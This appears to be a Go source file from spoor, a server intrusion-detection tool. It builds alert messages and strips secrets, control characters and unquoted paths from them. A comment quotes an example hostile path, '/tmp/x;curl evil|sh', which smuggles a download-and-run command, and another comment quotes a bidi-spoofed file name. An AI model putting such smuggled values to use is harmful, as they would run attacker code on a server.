// Package notify sends spoor's alerts to the channels a server operator
// chose (mail, Telegram, Discord, Slack, ntfy, a generic webhook) and always
// to the system log.
//
// Messages are built from findings but carry only safe fields: the title,
// reason, path, the command to verify, the finding ID and one-line evidence.
// File contents and password hashes are never sent.
package notify

import (
	"fmt"
	"regexp"
	"sort"
	"strings"
	"time"
	"unicode/utf8"

	"github.com/corvus-gateway/spoor/internal/check"
)

// Kind says why a message is sent.
type Kind string

const (
	// KindAlert reports new findings.
	KindAlert Kind = "alert"
	// KindTest is sent by `spoor notify test`.
	KindTest Kind = "test"
	// KindStarted reports suspicious findings already present when the
	// watcher started for the first time.
	KindStarted Kind = "started-with-findings"
	// KindTamper reports that the baseline signature became invalid.
	KindTamper Kind = "tamper"
	// KindWatcherDown reports that the watcher is not running although
	// watching is enabled.
	KindWatcherDown Kind = "watcher-down"
	// KindUnsafe reports that spoor's own files (settings, alert record)
	// sit in a directory another user can change.
	KindUnsafe Kind = "unsafe-files"
	// KindSummary is the optional weekly summary.
	KindSummary Kind = "summary"
)

// MaxListed is how many findings a message lists; the rest are counted.
const MaxListed = 15

// Finding is the part of a check.Finding that may leave the server.
type Finding struct {
	ID       string            `json:"id"`
	Check    string            `json:"check"`
	Severity check.Severity    `json:"severity"`
	Title    string            `json:"title"`
	Reason   string            `json:"reason,omitempty"`
	Path     string            `json:"path,omitempty"`
	PID      int               `json:"pid,omitempty"`
	Verify   string            `json:"verify,omitempty"`
	Evidence map[string]string `json:"evidence,omitempty"`
}

// Message is one notification.
type Message struct {
	Kind Kind
	// Host is the server's host name.
	Host string
	// Time is when the message was created.
	Time time.Time
	// Findings are the findings the message is about (may be empty).
	Findings []Finding
	// Note is one or two extra sentences ("present when watching
	// started", tamper details, summary counts).
	Note string
}

// Limits for one-line evidence.
const (
	maxEvidenceValue = 160
	maxEvidenceKeys  = 6
	maxLine          = 300
)

// sensitiveKey matches evidence keys that must never be sent even if a
// check put them there by mistake.
func sensitiveKey(k string) bool {
	k = strings.ToLower(k)
	for _, s := range []string{"password", "passwd", "secret", "token", "private", "hash_shadow", "shadow"} {
		if strings.Contains(k, s) {
			return true
		}
	}
	return false
}

// OneLine collapses whitespace and control characters and cuts s to n
// runes, so a field can never smuggle a multi-line file into a message.
func OneLine(s string, n int) string {
	var b strings.Builder
	space := false
	count := 0
	for _, r := range s {
		if r == utf8.RuneError || r < 0x20 || r == 0x7f || (r >= 0x80 && r <= 0x9f) || r == ' ' || r == ' ' {
			r = ' '
		}
		if (r >= 0x202a && r <= 0x202e) || (r >= 0x2066 && r <= 0x2069) || r == 0x200e || r == 0x200f {
			// Bidirectional controls can make a file name read
			// differently from what it is ("evil\u202etxt.sh").
			r = '?'
		}
		if r == ' ' || r == '\t' {
			if space {
				continue
			}
			space = true
			r = ' '
		} else {
			space = false
		}
		if count >= n {
			b.WriteString("…")
			break
		}
		b.WriteRune(r)
		count++
	}
	return strings.TrimSpace(b.String())
}

// shellSafe matches paths that need no quoting in a shell command.
var shellSafe = regexp.MustCompile(`^[A-Za-z0-9/._+:@%,=~-]*$`)

// shellQuote quotes s for a POSIX shell.
func shellQuote(s string) string {
	return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'"
}

// safeVerify keeps a person from running an intruder's command: the
// "look yourself" command is meant to be copied into a root shell, and a
// path an intruder chose ("/tmp/x;curl evil|sh", "$(...)") pasted into it
// unquoted would run. When the path needs quoting and the command does not
// contain it quoted, a plain, quoted listing of the path is shown instead.
func safeVerify(verify, path string) string {
	if verify == "" || path == "" || shellSafe.MatchString(path) || !strings.Contains(verify, path) {
		return verify
	}
	if q := shellQuote(path); strings.Contains(verify, q) && !strings.Contains(strings.ReplaceAll(verify, q, ""), path) {
		return verify
	}
	return "sudo ls -la -- " + shellQuote(path)
}

// FromCheck converts findings to their safe form, worst first.
func FromCheck(fs []check.Finding) []Finding {
	out := make([]Finding, 0, len(fs))
	for _, f := range fs {
		sf := Finding{
			ID:       OneLine(f.ID, 80),
			Check:    OneLine(f.Check, 80),
			Severity: f.Severity,
			Title:    OneLine(f.Title, maxLine),
			Reason:   OneLine(f.Reason, maxLine),
			Path:     OneLine(f.Path, maxLine),
			PID:      f.PID,
			Verify:   OneLine(safeVerify(f.Verify, f.Path), maxLine),
		}
		keys := make([]string, 0, len(f.Evidence))
		for k := range f.Evidence {
			if !sensitiveKey(k) {
				keys = append(keys, k)
			}
		}
		sort.Strings(keys)
		if len(keys) > maxEvidenceKeys {
			keys = keys[:maxEvidenceKeys]
		}
		if len(keys) > 0 {
			sf.Evidence = make(map[string]string, len(keys))
			for _, k := range keys {
				sf.Evidence[OneLine(k, 40)] = OneLine(f.Evidence[k], maxEvidenceValue)
			}
		}
		out = append(out, sf)
	}
	sort.SliceStable(out, func(i, j int) bool {
		if out[i].Severity != out[j].Severity {
			return out[i].Severity > out[j].Severity
		}
		return out[i].ID < out[j].ID
	})
	return out
}

// Worst returns the highest severity among the findings (Info if none).
func (m *Message) Worst() check.Severity {
	w := check.Info
	for _, f := range m.Findings {
		if f.Severity > w {
			w = f.Severity
		}
	}
	return w
}

// Urgent is true for messages a person should read now.
func (m *Message) Urgent() bool {
	switch m.Kind {
	case KindTamper, KindWatcherDown, KindUnsafe:
		return true
	case KindAlert, KindStarted:
		return m.Worst() >= check.Suspicious
	}
	return false
}

func plural(n int, one, many string) string {
	if n == 1 {
		return fmt.Sprintf("1 %s", one)
	}
	return fmt.Sprintf("%d %s", n, many)
}

func host(m *Message) string {
	if m.Host == "" {
		return "unknown host"
	}
	return OneLine(m.Host, 100)
}

// Subject is a one-line headline (mail subject, push title).
func (m *Message) Subject() string {
	h := host(m)
	switch m.Kind {
	case KindTest:
		return fmt.Sprintf("[spoor] %s: test alert", h)
	case KindTamper:
		return fmt.Sprintf("[spoor] %s: baseline was modified outside spoor", h)
	case KindWatcherDown:
		return fmt.Sprintf("[spoor] %s: watcher not running", h)
	case KindUnsafe:
		return fmt.Sprintf("[spoor] %s: spoor's files can be changed by another user", h)
	case KindSummary:
		return fmt.Sprintf("[spoor] %s: weekly summary", h)
	case KindStarted:
		return fmt.Sprintf("[spoor] %s: %s present when watching started (%s)", h,
			plural(len(m.Findings), "finding", "findings"), strings.ToUpper(m.Worst().String()))
	}
	n := len(m.Findings)
	if n == 1 {
		f := m.Findings[0]
		return fmt.Sprintf("[spoor] %s: %s: %s", h, strings.ToUpper(f.Severity.String()), OneLine(f.Title, 120))
	}
	return fmt.Sprintf("[spoor] %s: %s (worst: %s)", h, plural(n, "new finding", "new findings"), strings.ToUpper(m.Worst().String()))
}

// Intro is the first paragraph of the body.
func (m *Message) Intro() string {
	h := host(m)
	switch m.Kind {
	case KindTest:
		return fmt.Sprintf("This is a test alert from spoor on %s. If you can read this, the channel works.", h)
	case KindTamper:
		return fmt.Sprintf("The accepted baseline on %s no longer matches its signature: someone changed it without `spoor accept`. An intruder may be hiding traces. Check it, then run `sudo spoor accept --reset` and `sudo spoor scan`.", h)
	case KindWatcherDown:
		return fmt.Sprintf("Watching is enabled on %s, but the spoor watcher is not running. Was it stopped? An intruder stopping the watcher is itself a trace. Check with `sudo spoor status` and `journalctl -u spoor`.", h)
	case KindUnsafe:
		return fmt.Sprintf("On %s, a directory holding spoor's settings or alert record can be changed by a user other than root, so spoor's results there cannot be trusted. spoor does not write there until this is fixed. Was it changed on purpose?", h)
	case KindSummary:
		return fmt.Sprintf("Weekly summary from spoor on %s.", h)
	case KindStarted:
		return fmt.Sprintf("spoor started watching %s. These findings were already present when watching started and are not accepted yet:", h)
	}
	return fmt.Sprintf("spoor found %s on %s:", plural(len(m.Findings), "new trace", "new traces"), h)
}

// FindingText renders one finding as a few plain lines.
func FindingText(f Finding) string {
	var b strings.Builder
	fmt.Fprintf(&b, "[%s] %s\n", strings.ToUpper(f.Severity.String()), f.Title)
	if f.Path != "" {
		fmt.Fprintf(&b, "  path: %s\n", f.Path)
	}
	if f.PID != 0 {
		fmt.Fprintf(&b, "  pid: %d\n", f.PID)
	}
	if f.Reason != "" {
		fmt.Fprintf(&b, "  why: %s\n", f.Reason)
	}
	if len(f.Evidence) > 0 {
		keys := make([]string, 0, len(f.Evidence))
		for k := range f.Evidence {
			keys = append(keys, k)
		}
		sort.Strings(keys)
		parts := make([]string, 0, len(keys))
		for _, k := range keys {
			parts = append(parts, k+"="+f.Evidence[k])
		}
		fmt.Fprintf(&b, "  evidence: %s\n", OneLine(strings.Join(parts, "; "), maxLine))
	}
	if f.Verify != "" {
		fmt.Fprintf(&b, "  look yourself: %s\n", f.Verify)
	}
	fmt.Fprintf(&b, "  id: %s\n", f.ID)
	fmt.Fprintf(&b, "  if this is expected: sudo spoor accept %s\n", f.ID)
	return b.String()
}

// Text renders the whole message as plain text. limit > 0 cuts the text to
// at most limit bytes (chat services cap message size); the cut always
// keeps the headline and ends with a hint to run `spoor scan`.
func (m *Message) Text(limit int) string {
	var b strings.Builder
	b.WriteString(m.Subject())
	b.WriteString("\n\n")
	b.WriteString(m.Intro())
	b.WriteString("\n")
	if m.Note != "" {
		b.WriteString(OneLine(m.Note, 600))
		b.WriteString("\n")
	}
	tail := fmt.Sprintf("\nTime: %s\nSee all details: sudo spoor scan\n", m.Time.UTC().Format("2006-01-02 15:04:05 UTC"))
	more := func(n int) string {
		return fmt.Sprintf("\n... and %s. Run `sudo spoor scan` to see all.\n", plural(n, "more finding", "more findings"))
	}
	for i, f := range m.Findings {
		ft := "\n" + FindingText(f)
		rest := len(m.Findings) - i
		if i >= MaxListed || (limit > 0 && b.Len()+len(ft)+len(more(rest))+len(tail) > limit) {
			b.WriteString(more(rest))
			break
		}
		b.WriteString(ft)
	}
	b.WriteString(tail)
	s := b.String()
	if limit > 0 && len(s) > limit {
		s = truncateBytes(s, limit-len("…")) + "…"
	}
	return s
}

// truncateBytes cuts s to at most n bytes without splitting a rune.
func truncateBytes(s string, n int) string {
	if n <= 0 {
		return ""
	}
	if len(s) <= n {
		return s
	}
	for n > 0 && !utf8.RuneStart(s[n]) {
		n--
	}
	return s[:n]
}

// LogLines renders the message for the system log: one line per finding
// so log searches and SIEMs can pick them up.
func (m *Message) LogLines() []string {
	head := fmt.Sprintf("spoor %s: %s", m.Kind, m.Subject())
	if m.Note != "" {
		head += " — " + OneLine(m.Note, 300)
	}
	lines := []string{head}
	for _, f := range m.Findings {
		l := fmt.Sprintf("spoor finding: severity=%s id=%s check=%s title=%q", f.Severity, f.ID, f.Check, f.Title)
		if f.Path != "" {
			l += fmt.Sprintf(" path=%q", f.Path)
		}
		if f.PID != 0 {
			l += fmt.Sprintf(" pid=%d", f.PID)
		}
		lines = append(lines, l)
	}
	return lines
}
